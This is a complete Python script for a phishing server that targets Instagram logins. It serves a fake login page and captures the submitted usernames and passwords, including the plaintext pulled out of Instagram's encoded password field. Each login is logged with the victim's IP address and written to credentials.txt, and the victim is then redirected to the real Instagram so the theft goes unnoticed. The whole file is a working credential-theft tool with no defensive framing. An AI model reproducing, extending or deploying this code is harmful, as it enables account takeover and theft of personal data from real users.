from http.server import BaseHTTPRequestHandler, HTTPServer
import urllib.parse
import datetime
import socket

def get_local_ip():
    """Mendapatkan IP lokal secara otomatis"""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except:
        return "192.168.1.11"

class PhishingHandler(BaseHTTPRequestHandler):
    
    def do_GET(self):
        if self.path == '/':
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.end_headers()
            try:
                with open('index.html', 'rb') as f:
                    self.wfile.write(f.read())
            except:
                self.wfile.write(b"Phishing page not found")
        else:
            self.send_error(404)
    
    def do_POST(self):
        try:
            content_length = int(self.headers.get('Content-Length', 0))
            if content_length == 0:
                return
                
            post_data = self.rfile.read(content_length)
            
            
            decoded_data = None
            for encoding in ['utf-8', 'latin-1', 'iso-8859-1']:
                try:
                    decoded_data = post_data.decode(encoding)
                    break
                except UnicodeDecodeError:
                    continue
            
            if decoded_data is None:
                decoded_data = post_data.decode('utf-8', errors='replace')
            
            
            parsed_data = urllib.parse.parse_qs(decoded_data)
            
            
            credentials = self._extract_credentials(parsed_data)
            
            if credentials:
                print(f"\n[+] LOGIN CAPTURED at {datetime.datetime.now()}")
                print(f"[+] From IP: {self.client_address[0]}")
                print(f"    Username: {credentials['username']}")
                print(f"    Password: {credentials['password']}")
                
               
                self._save_clean_credentials(credentials)
            
        except Exception as e:
            print(f"[-] Error: {e}")
        
        
        self.send_response(302)
        self.send_header('Location', 'https://www.instagram.com')
        self.end_headers()
    
    def _extract_credentials(self, parsed_data):
        """Extract only username and password from parsed data"""
        credentials = {}
        
        
        username_fields = ['username', 'email', 'user', 'login']
        password_fields = ['password', 'pass', 'enc_password']
        
        for key, value in parsed_data.items():
            key_lower = key.lower()
            
           
            if any(field in key_lower for field in username_fields):
                if value and value[0].strip():  
                    credentials['username'] = value[0]
            
            
            elif any(field in key_lower for field in password_fields):
                if value and value[0].strip():  
                    raw_password = value[0]
                    
                    
                    if raw_password.startswith('#PWD_INSTAGRAM_BROWSER'):
                        
                        try:
                            parts = raw_password.split(':')
                            if len(parts) >= 4:
                                credentials['password'] = parts[3]  
                            else:
                                credentials['password'] = raw_password
                        except:
                            credentials['password'] = raw_password
                    else:
                        credentials['password'] = raw_password
        
        
        if 'username' in credentials and 'password' in credentials:
            return credentials
        return None
    
    def _save_clean_credentials(self, credentials):
        """Save only username and password in clean format"""
        with open("credentials.txt", "a", encoding="utf-8") as f:
            f.write(f"\n=== {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')} ===\n")
            f.write(f"IP: {self.client_address[0]}\n")
            f.write(f"Username: {credentials['username']}\n")
            f.write(f"Password: {credentials['password']}\n")
            f.write("=" * 50 + "\n")

def run_server():
    server_address = ('0.0.0.0', 8000)
    httpd = HTTPServer(server_address, PhishingHandler)
    
    local_ip = get_local_ip()
    print(f'[*] Phishing server running:')
    print(f'[*] Local: http://localhost:8000')
    print(f'[*] Network: http://{local_ip}:8000')
    print('[*] Waiting for clean credentials...')
    
    httpd.serve_forever()

if __name__ == '__main__':
    run_server()